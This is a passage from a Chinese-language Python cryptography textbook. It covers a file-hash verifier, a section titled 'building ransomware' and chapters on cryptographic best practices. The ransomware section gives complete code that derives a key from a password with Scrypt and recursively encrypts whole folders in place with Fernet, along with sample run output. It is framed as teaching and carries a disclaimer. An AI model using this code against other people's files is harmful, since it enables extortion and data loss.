parser = argparse.ArgumentParser(description="Verify the hash of a downloaded software file.")
# Define two command-line arguments:
# -f or --file: Path to the downloaded software file (required).
# --hash: Expected hash value (required).
parser.add_argument("-f", "--file", dest="downloaded_file", required=True,
    help="Path to the downloaded software file")
parser.add_argument("--hash", dest="expected_hash", required=True,
    help="Expected hash value")

# Parse the command-line arguments provided when running the script.
args = parser.parse_args()

# Check if the required command-line arguments were provided.
if not args.downloaded_file or not args.expected_hash:
    # Print an error message in red using 'colorama'.
    print(f"{Fore.RED}[-] Please Specify the file to validate and its Hash.")
    # Exit the script.
    sys.exit()
```

我们为程序添加了参数标志。用户可以使用 `-f` 或 `--file` 指定待验证的文件，使用 `--hash` 指定文件的预期哈希值。最后：

```
# Check if the hash of the file is accurate by calling the verify_hash function.
if verify_hash(args.downloaded_file, args.expected_hash):
    # If the hash is accurate, print a success message in green.
    print(f"{Fore.GREEN}[+] Hash verification successful. The software is authentic.")
else:
    # If the hash does not match, print an error message in red.
    print(f"{Fore.RED}[-] Hash verification failed. The software may have been tampered with or is not authentic.")
```

我们使用 `verify_hash()` 函数来检查下载的文件是否符合预期。

就是这样！我们成功构建了一个简单但功能强大的脚本，可用于验证下载内容以确保其完整性。

现在，让我们测试代码。本次演示将使用 VLC 媒体播放器。选择它是因为 VLC 是一款非常流行的媒体播放器。即使你已安装，也可以为演示重新下载，因为我们无需实际安装即可完成验证。

请访问其[官网](https://www.videolan.org/vlc/)。你会看到类似界面：

![](img/726bdabf3ce47ebeeab4856974fc5e92_126_0.png)

点击 **Download VLC** 按钮，你会看到：

![](img/726bdabf3ce47ebeeab4856974fc5e92_126_1.png)

点击 **Display checksum** 按钮后，将显示以下 SHA-256 校验和：

![](img/726bdabf3ce47ebeeab4856974fc5e92_127_0.png)

顺便说明，如果你跳过了哈希章节的学习：在计算和数据验证中，校验和是从数据派生出的哈希值，用于确保数据完整性。这正是我们下载完成后用于验证的依据。

现在我们已下载待测试的软件（VLC），让我们运行程序。请注意，我的下载文件与 Python 脚本位于同一工作目录。你无需这样做，只需确保在指定测试文件时提供完整路径：

```
$ python file_validator.py -f E:\Downloads\vlc-3.0.20-win32.exe --hash e197583514fa600f24a3b88cf6b24102c5c09dc39bad6ac9626bd55f23ff9def
[+] Hash verification successful. The software is authentic.
```

其他防止数据篡改的安全措施包括：

1. **使用 HTTPS：** 确保访问的网站使用 HTTPS 进行安全通信。大多数现代浏览器会在地址栏显示锁形图标表示连接安全。
2. **验证证书：** 访问安全网站时，请注意 SSL/TLS 证书。检查证书详情是否与网站域名匹配。现代浏览器会自动完成此操作，因此若收到证书警告请保持警惕。
3. **公共 Wi-Fi：** 避免在公共 Wi-Fi 网络上进行敏感操作或登录账户。如需使用公共 Wi-Fi，建议通过虚拟专用网络（VPN）加密连接。
4. **保持软件更新：** 定期更新操作系统、浏览器和安全软件。这些更新通常包含安全漏洞补丁。
5. **自我教育：** 持续了解常见网络威胁和最佳安全实践。保持信息更新至关重要。

至此，本节内容结束！我们借助 `hashlib` 等实用库，在 Python 中成功构建了文件校验和验证器。

## 6.8 用 Python 构建勒索软件

勒索软件是一种恶意软件，它会加密系统文件，只有在向攻击者支付赎金后才会解密。

正如我们之前讨论的，两种主要的加密方法是（密钥）对称加密和公钥（非对称）加密。对称加密使用相同密钥进行加密和解密。本程序将采用此方法。

勒索软件有多种类型。本教程构建的版本使用相同密码加密和解密数据。换句话说，我们使用密钥派生函数从密码生成密钥。理论上，当受害者支付赎金后，我们只需提供密码即可解密其文件。

因此，我们不随机生成密钥，而是使用密码派生密钥，相关算法包括 [Scrypt](https://en.wikipedia.org/wiki/Scrypt)——由 Colin Percival 于 2009 年创建的基于密码的密钥派生函数。

### 入门指南

首先，像往常一样，新建一个文件，命名为 `ransomware.py`，并导入以下内容：

```python
import pathlib
import secrets
import os
import base64
import getpass
import cryptography
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives.kdf.scrypt import Scrypt
```

现在不用担心这些导入的库，我们将在后续过程中逐步解释代码的每个部分。

### 从密码派生密钥

首先，密钥派生函数需要在密码哈希之前添加随机比特；这些比特通常被称为盐值，它们有助于增强安全性并抵御字典攻击和暴力破解攻击。让我们使用 `secrets` 模块创建一个生成盐值的函数：

```python
def generate_salt(size=16):
    """Generate the salt used for key derivation,
    `size` is the length of the salt to generate"""
    return secrets.token_bytes(size)
```

我们使用 `secrets` 模块而不是 `random`，因为 `secrets` 用于生成适用于密码生成、安全令牌、盐值等的密码学强随机数。

接下来，让我们创建一个从密码和盐值派生密钥的函数：

```python
def derive_key(salt, password):
    """Derive the key from the `password` using the passed `salt`"""
    kdf = Scrypt(salt=salt, length=32, n=2**14, r=8, p=1)
    return kdf.derive(password.encode())
```

我们通过传递以下参数来初始化 Scrypt 算法：

- `salt`。
- 密钥的期望 `length`（本例中为 32）。
- `n`：CPU/内存成本参数，必须大于 1 且是 2 的幂。
- `r`：块大小参数。
- `p`：并行化参数。

如[文档](https://docs.python.org/3/library/hashlib.html)中所述，`n`、`r` 和 `p` 可以调整 Scrypt 算法的计算和内存成本。[RFC 7914](https://tools.ietf.org/html/rfc7914) 建议 `r=8`，`p=1`，而[原始 Scrypt 论文](https://www.tarsnap.com/scrypt/scrypt.pdf)建议对于交互式登录，`n` 的最小值应为 `2**14`，对于更敏感的文件则为 `2**20`。您可以查看[文档](https://docs.python.org/3/library/hashlib.html)获取更多信息。

接下来，我们创建一个加载先前生成的盐值的函数：

```python
def load_salt():
    # load salt from salt.salt file
    return open("salt.salt", "rb").read()
```

现在我们有了盐值生成和密钥派生函数，让我们创建从密码生成密钥的核心函数：

```python
def generate_key(password, salt_size=16, load_existing_salt=False,
                 save_salt=True):
    """Generates a key from a `password` and the salt.
    If `load_existing_salt` is True, it'll load the salt from a file
    in the current directory called "salt.salt".
    If `save_salt` is True, then it will generate a new salt
    and save it to `salt.salt` """
    if load_existing_salt:
        # load existing salt
        salt = load_salt()
    elif save_salt:
        # generate new salt and save it
        salt = generate_salt(salt_size)
        with open("salt.salt", "wb") as salt_file:
            salt_file.write(salt)
    # generate the key from the salt and the password
    derived_key = derive_key(salt, password)
    # encode it using Base 64 and return it
    return base64.urlsafe_b64encode(derived_key)
```

上述函数接受以下参数：

- `password`：用于生成密钥的密码字符串。
- `salt_size`：一个整数，表示要生成的盐值大小。
- `load_existing_salt`：一个布尔值，指示是否加载先前生成的盐值。
- `save_salt`：一个布尔值，指示是否保存生成的盐值。

在我们加载或生成新的盐值后，我们使用 `derive_key()` 函数从密码派生密钥，并将密钥作为 Base64 编码的文本返回。

### 文件加密

现在，我们进入最激动人心的部分，加密和解密函数：

```python
def encrypt(filename, key):
    """Given a filename (str) and key (bytes), it encrypts the file and write it"""
    f = Fernet(key)
    with open(filename, "rb") as file:
        # read all file data
        file_data = file.read()
    # encrypt data
    encrypted_data = f.encrypt(file_data)
    # write the encrypted file
    with open(filename, "wb") as file:
        file.write(encrypted_data)
```

非常直接，在我们使用传递给此函数的密钥创建 Fernet 对象后，我们读取文件数据并使用 Fernet.encrypt() 方法对其进行加密。

之后，我们获取加密数据，并通过简单地以相同的原始名称写入文件，用加密文件覆盖原始文件。

### 文件解密

好的，完成了。现在进入解密函数，过程相同，只是我们将使用 Fernet 对象的 decrypt() 函数而不是 encrypt()：

```python
def decrypt(filename, key):
    """Given a filename (str) and key (bytes), it decrypts the file and write it"""
    f = Fernet(key)
    with open(filename, "rb") as file:
        # read the encrypted data
        encrypted_data = file.read()
    # decrypt data
    try:
        decrypted_data = f.decrypt(encrypted_data)
    except cryptography.fernet.InvalidToken:
        print("[!] Invalid token, most likely the password is incorrect")
        return
    # write the original file
    with open(filename, "wb") as file:
        file.write(decrypted_data)
```

我们添加了一个简单的 try-except 块来处理密码不正确时的异常。

### 加密和解密文件夹

太棒了！在测试我们的函数之前，我们需要记住，勒索软件加密的是整个文件夹甚至整个计算机系统，而不仅仅是单个文件。

因此，我们必须编写代码来加密文件夹及其子文件夹和文件。让我们从加密文件夹开始：

```python
def encrypt_folder(foldername, key):
    # if it's a folder, encrypt the entire folder (i.e all the containing files)
    for child in pathlib.Path(foldername).glob("*"):
        if child.is_file():
            print(f"[*] Encrypting {child}")
            # encrypt the file
            encrypt(child, key)
        elif child.is_dir():
            # if it's a folder, encrypt the entire folder by calling this function recursively
            encrypt_folder(child, key)
```

并不复杂；我们使用 `pathlib` 模块的 `Path()` 类中的 `glob()` 方法来获取该文件夹中的所有子文件夹和文件。它与 `os.scandir()` 类似，只是 `pathlib` 返回的是 `Path` 对象，而不是普通的 Python 字符串。

在 for 循环内部，我们检查这个子路径对象是文件还是文件夹。如果是文件，我们使用之前定义的 `encrypt()` 函数。如果是文件夹，我们递归运行 `encrypt_folder()`，但将子路径传递给 `foldername` 参数。

解密文件夹也是一样：

```python
def decrypt_folder(foldername, key):
    # if it's a folder, decrypt the entire folder
    for child in pathlib.Path(foldername).glob("*"):
        if child.is_file():
            print(f"[*] Decrypting {child}")
            # decrypt the file
            decrypt(child, key)
        elif child.is_dir():
            # if it's a folder, decrypt the entire folder by calling this
            # function recursively
            decrypt_folder(child, key)
```

太好了！现在，我们要做的就是使用 `argparse` 模块，使我们的脚本尽可能易于从命令行使用：

```python
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="File Encryptor Script with a Password")
    parser.add_argument("path", help="Path to encrypt/decrypt, can be a file or an entire folder")
    parser.add_argument("-s", "--salt-size", help="If this is set, a new salt with the passed size is generated",
                        type=int)
    parser.add_argument("-e", "--encrypt", action="store_true",
                        help="Whether to encrypt the file/folder, only -e or -d can be specified.")
    parser.add_argument("-d", "--decrypt", action="store_true",
                        help="Whether to decrypt the file/folder, only -e or -d can be specified.")
    # parse the arguments
    args = parser.parse_args()
    # get the password
    if args.encrypt:
        password = getpass.getpass("Enter the password for encryption: ")
    elif args.decrypt:
        password = getpass.getpass("Enter the password you used for encryption: ")
    # generate the key
    if args.salt_size:
        key = generate_key(password, salt_size=args.salt_size, save_salt=True)
    else:
        key = generate_key(password, load_existing_salt=True)
    # get the encrypt and decrypt flags
    encrypt_ = args.encrypt
```

decrypt_ = args.decrypt
# 检查是否同时指定了加密和解密
if encrypt_ and decrypt_:
    raise TypeError("请指定您是要加密文件还是解密文件。")
elif encrypt_:
    if os.path.isfile(args.path):
        # 如果是文件，则加密它
        encrypt(args.path, key)
    elif os.path.isdir(args.path):
        encrypt_folder(args.path, key)
elif decrypt_:
    if os.path.isfile(args.path):
        decrypt(args.path, key)
    elif os.path.isdir(args.path):
        decrypt_folder(args.path, key)
else:
    raise TypeError("请指定您是要加密文件还是解密文件。")

好的，我们预计总共需要四个参数，分别是：要加密或解密的文件夹/文件路径、盐值大小（如果提供，则会生成指定大小的新盐值），以及通过 `-e` 或 `-d` 参数分别指定是加密还是解密。

### 运行代码

要测试我们的脚本，你需要准备一些不需要的文件，或者在电脑上其他地方有这些文件的副本。就我而言，我在 `ransomware.py` 所在的同一目录下创建了一个名为 `test-folder` 的文件夹，并放入了一些 PDF 文档、图片、文本文件等。以下是其内容：

| 名称 | 修改日期 | 类型 | 大小 |
|---|---|---|---|
| Documents | 2022/7/11 上午 11:45 | 文件夹 | |
| Files | 2022/7/11 上午 11:46 | 文件夹 | |
| Pictures | 2022/7/11 上午 11:45 | 文件夹 | |
| test | 2022/7/11 上午 11:51 | 文本文档 | 1 KB |
| test2 | 2022/7/11 上午 11:51 | 文本文档 | 1 KB |
| test3 | 2022/7/11 上午 11:51 | 文本文档 | 2 KB |

以下是 **Files** 文件夹内的内容：

| 名称 | 修改日期 | 类型 |
|---|---|---|
| Archive | 2022/7/11 上午 11:46 | 文件夹 |
| Programs | 2022/7/11 上午 11:47 | 文件夹 |

其中 **Archive** 和 **Programs** 包含一些 zip 文件和可执行文件，让我们尝试加密整个 `test-folder` 文件夹：

```
$ python ransomware.py -e test-folder -s 32
```

你必须指定 `-s` 参数，我将盐值大小指定为 32，并将 `test-folder` 传递给脚本。系统会提示你输入加密密码；我们使用 "1234"：

```
$ python ransomware.py -e test-folder -s 32
Enter the password for encryption:
[*] Encrypting test-folder\Documents\free-Chapter 1_
Introduction-to-PDF-Processing-in-Python.pdf
[*] Encrypting test-folder\Documents\free-Chapter_2_Building_Malware.pdf
[*] Encrypting test-folder\Files\Archive\my-archive.zip
[*] Encrypting test-folder\Files\Programs\7z2107-x64.exe
[*] Encrypting test-folder\Pictures\cat face flat.jpg
[*] Encrypting test-folder\Pictures\cute_dog_flat_light.png
[*] Encrypting test-folder\test.txt
[*] Encrypting test-folder\test2.txt
[*] Encrypting test-folder\test3.txt
```

系统会提示你输入密码，`get_pass()` 函数会隐藏你输入的字符，因此更安全。

看起来脚本成功加密了整个文件夹！你可以在自己准备的文件夹上测试一下（我坚持建议，请不要在需要且没有副本的文件上使用它）。

文件保持相同的扩展名，但如果你右键点击，将无法读取任何内容。

你还会注意到当前工作目录中出现了 `salt.salt` 文件。不要删除它，因为解密过程需要它。

让我们尝试用错误的密码解密，比如 "1235" 而不是 "1234"：

```
$ python ransomware.py test-folder -d
Enter the password you used for encryption:
[*] Decrypting test-folder\Documents\free-Chapter 1_Introduction-to-PDF-Processing-in-Python.pdf
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\Documents\free-Chapter_2_Building_Malware.pdf
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\Files\Archive\my-archive.zip
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\Files\Programs\7z2107-x64.exe
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\Pictures\cat face flat.jpg
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\Pictures\cute_dog_flat_light.png
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\test.txt
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\test2.txt
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\test3.txt
[!] Invalid token, most likely the password is incorrect
```

现在让我们用正确的密码解密：

```
$ python ransomware.py test-folder -d
Enter the password you used for encryption:
[*] Decrypting test-folder\Documents\free-Chapter 1_ Introduction-to-PDF-Processing-in-Python.pdf
[*] Decrypting test-folder\Documents\free-Chapter_2_Building_Malware.pdf
[*] Decrypting test-folder\Files\Archive\my-archive.zip
[*] Decrypting test-folder\Files\Programs\7z2107-x64.exe
[*] Decrypting test-folder\Pictures\cat face flat.jpg
[*] Decrypting test-folder\Pictures\cute_dog_flat_light.png
[*] Decrypting test-folder\test.txt
[*] Decrypting test-folder\test2.txt
[*] Decrypting test-folder\test3.txt
```

整个文件夹现在恢复到原始状态，所有文件都可读，所以它工作正常！

> 需要注意的是，创建和传播勒索软件是非法且不道德的。它会通过破坏个人和组织的运营，并可能让他们花费大量金钱来恢复文件，从而造成重大损害。负责任地使用加密并仅用于合法目的非常重要。

### 结论

本节描述了创建勒索软件的过程，勒索软件是一种恶意软件，它会加密受害者的文件并要求支付赎金以换取解密密钥。该密钥使用 Scrypt 算法和盐值从密码派生而来，这有助于加强密钥派生过程的安全性。虽然加密可以是保护数据的有用工具，但负责任地使用它并避免创建或传播像勒索软件这样的恶意软件非常重要，因为它可能造成重大损害并且是非法的。这一章非常长！我们将在下一章再见，届时我们将深入探讨密码学的最佳实践和注意事项。

# 第7章：最佳实践与安全考量

## 7.1 密码学最佳实践

在学习了大量密码学知识甚至实现了项目之后，我认为这是一个讨论密码学背景下最佳实践和安全考量的好时机。

在复杂的密码学领域，遵守最佳实践对于确保加密通信的安全性和有效性至关重要。在此，我们探讨构成强大密码学系统基础的关键实践。

1.  **密钥生成：** 随机性至关重要。确保密码学密钥是使用真正的随机过程生成的。可预测的密钥容易受到攻击。在 Python 中，至关重要的是使用 `secrets` 模块而不是 `random` 模块，因为前者专为生成密码学强度的随机数而设计，确保了更高的安全性和不可预测性。
2.  **密钥管理：** 极其小心地保护密码学密钥。采用安全的密钥管理实践以防止未经授权的访问。
3.  **密钥长度：** 较长的密钥通常提供更高的安全性。了解特定算法的推荐密钥长度，以抵御不断演变的威胁。
4.  **定期更新密钥：** 定期更新密码学密钥。此实践通过减轻与长期使用密钥相关的风险来增强安全性。
5.  **算法选择：** 保持最新，选择广泛接受和经过审查的密码学算法。了解最新发展和漏洞，以便相应地调整您的选择。
6.  **安全通信协议**：分层保护。实施安全通信协议（如 TLS）以通过网络传输加密数据。仅靠加密可能不够；整个通信通道都应该是安全的。
7.  **避免通过模糊实现安全**：透明性很重要，不鼓励依赖算法或方法的保密性。安全性应源于算法和密钥的强度，而不是将其隐藏。
8.  **定期审计和评估**：对密码学系统进行定期的安全审计和评估。及时识别和解决漏洞，以维持强大的安全性。
9.  **用户认证**：密码学超越了消息加密。实施安全的用户认证机制，确保只有授权人员才能访问加密内容。在 Python 的背景下，这可以涉及多种利用密码学原理来认证用户的策略和工具。例如，Python 开发者可以使用密码学哈希函数来安全地存储和验证用户密码。密码不是以纯文本形式存储（这非常不安全），而是首先使用密码学哈希函数（如我们在哈希章节中看到的 `hashlib` 库提供的函数）进行哈希处理，然后存储。在认证期间，用户提供的密码再次被哈希处理，并将结果与存储的哈希值进行比较。这种方法确保即使数据存储被泄露，实际密码也不会暴露。
10. **文档化策略**：建立全面的密码学策略和程序。记录密钥如何生成、管理和已更新。这确保了整个组织的一致性和对最佳实践的遵循。

11. **响应计划：** 为意外情况做好准备。制定针对安全事件的响应计划。准备好应对和恢复加密基础设施中潜在的漏洞或安全漏洞。

遵循这些密码学最佳实践，可以构建抵御潜在威胁和漏洞的坚固防线。我们应始终尽力跟上最新的发展趋势。

## 7.2 密钥管理与存储

在迷人的密码学领域，让我们通过类比保管家门钥匙来揭开密钥管理的奥秘。以下是对每项实践的深入探讨：

1.  **谁获得密钥：** 选择性信任。像分发家门钥匙一样分发加密密钥——只给你信任的人。建立角色和职责，确保访问权限是排他性的，并与特定任务对齐。
2.  **保护密钥的“家”：** 想象你的家门钥匙放在一个安全的锁盒里，如果有人试图篡改，它会显示出来。将此概念应用于加密密钥，使用先进的存储方法来检测和警报未授权的访问尝试。
3.  **照顾密钥的“生命周期”：** 将密钥的生命周期想象成一个精心规划的旅程。从创建到退役，每个阶段都经过仔细考量。确保密钥安全生成、安全分发、明智使用、定期轮换，并负责任地退役。
4.  **密钥的备份计划：** 就像你可能会存放一把备用家门钥匙以备紧急情况一样，加密密钥也有备份计划。实施冗余副本和恢复程序，确保在意外事件中能够快速恢复。
5.  **密切关注密钥：** 想象一个安全摄像头全天候监视着你的家门钥匙。对加密密钥应用同样的审查力度——持续监控它们。定期审计密钥使用情况，检测异常，并迅速响应任何不规则情况，以确保密钥的持续安全。

通过采纳这些实践，你不仅保护了你的加密密钥，也为抵御潜在威胁做出了贡献，构建了坚固的防线。正如你采取措施保护你的家一样，这些原则为你的敏感信息构建了一道数字盾牌。

## 7.3 常见的密码学陷阱

只谈密码学而不指出其陷阱是不公平的。我们必须意识到那些可能让我们栽跟头的常见陷阱。让我们探讨一些需要谨慎行事的领域：

1.  **假设“不可破解”意味着永远：** 没有什么是永恒的，密码学方法也不例外。避免假设某种方法是永久不可破解的。随时了解新出现的威胁，并更新你的方法。
2.  **忽视密钥管理：** 正如你现在所知，密钥就像是密码学的“秘方”。忽视如何管理和保护它们可能导致漏洞。始终优先考虑智能的密钥管理。
3.  **忽视定期系统审计：** 想象一下不检查你家里的薄弱环节。忽视定期系统审计可能会让漏洞未被发现。定期审计你的密码学系统，以便在潜在问题出现之前领先一步。
4.  **忽视实现细节：** 即使是最好的计划，如果执行不力也会失败。忽视实现细节，例如正确使用算法或安全编码，可能会削弱最强的密码学意图。
5.  **假设加密能解决一切：** 加密很强大，但不是万能药。假设它能解决所有安全问题可能会让其他领域变得脆弱。始终考虑整体的安全方法。

意识到这些陷阱有助于我们自信且有远见地驾驭密码学领域。这并非要完全避免挑战，而是要准备好直面它们。

## 7.4 密码学的未来

随着技术的不断进步，密码学也必将取得进展。让我们来看看未来的几个趋势。

1.  **抗量子性：** 量子安全密码学。随着量子计算的临近，密码学界正在积极开发抵抗量子攻击的方法。预计会向量子安全密码算法转变，以确保量子时代的数据安全。
2.  **同态加密：** 一个突破性的概念，允许在不解密的情况下对加密数据进行计算。这项技术在隐私至关重要的领域（如医疗保健和金融）中，为安全的数据处理带来了希望。
3.  **区块链与加密货币：** 基于区块链技术，利用密码学原理实现安全、透明和防篡改的交易。关注区块链与密码学集成的进步，这将影响金融和寻求去中心化安全性的各个行业。
4.  **人工智能与密码分析：** 自适应的威胁与防御。人工智能的兴起为网络安全引入了一个新的维度。人工智能驱动的安全解决方案与人工智能指导的密码分析一同出现，创造了一个动态的格局，其中自适应的威胁和防御将塑造数字安全的未来。
5.  **隐私保护技术：** 密码学与生物识别技术相结合，以增强身份验证方法。此外，隐私保护技术（如机密计算和匿名凭证）为个人可以在不损害隐私的情况下自信地在线互动铺平了道路。

当我们探索密码学的前沿时，这些趋势——远非仅仅是技术的转变——标志着对我们数字时代不断演变的挑战的战略性回应。拥抱这些发展的复杂性和深度，因为密码学正在塑造数字安全的未来。

### 结论

在结束我们对这本《Python密码学》的探索之旅时，我们已经揭开了这个关键领域复杂的图景。从历史密码到尖端算法，我们的探索为理解密码学在现代网络安全中的作用奠定了基础。

在我们分别之际，请记住，密码学不仅仅是一套技术；它是一个不断发展的学科，适应着我们数字环境带来的挑战。分享的项目和实践见解旨在赋予你实践经验，促进对密码学原理更深刻的理解。

正如我们所讨论的，密码学的未来充满了令人兴奋的发展，从抗量子策略到人工智能的威胁与集成。保持好奇心，保持积极主动，并在不断演变的数字安全领域继续你的旅程。

我们希望这段旅程为你提供了实用的技能，并点燃了你进一步探索的持久好奇心。密码学的世界等待着你持续的探索，我们鼓励你在这个迷人的领域继续追求知识。

感谢你陪伴我们完成这次密码学之旅。愿你在Python和密码学方面的努力既有收获又安全。编码愉快，计算安全！